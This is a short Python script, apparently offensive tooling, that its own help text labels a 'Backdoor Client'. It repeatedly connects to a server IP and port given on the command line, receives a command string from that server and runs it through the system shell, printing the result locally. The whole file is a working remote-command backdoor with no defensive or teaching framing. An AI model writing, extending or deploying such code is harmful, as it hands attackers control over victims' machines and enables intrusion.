import socket
import time
import argparse
# import json
import subprocess

def connect(ip, port):
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    while True:
        try:
            s.connect((ip, port))
            print("Connected")
            data = s.recv(1024).decode()
            print(f"Received: {data}")
            process = subprocess.Popen(data, shell=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE, universal_newlines=True)
            output = process.stdout.read() + process.stderr.read()
            print(f"Output: {output}")
            break
        except ConnectionRefusedError:
            print("Connection failed, retrying...")
            time.sleep(1)
    s.close()

def main():
    parser = argparse.ArgumentParser(description="Backdoor Client")
    parser.add_argument('--ip', required=True, help="server ip to connect")
    parser.add_argument('--port', required=True, type=int, help="port to connect to")
    args = parser.parse_args()

    connect(args.ip, args.port)

if __name__ == "__main__":
    main()
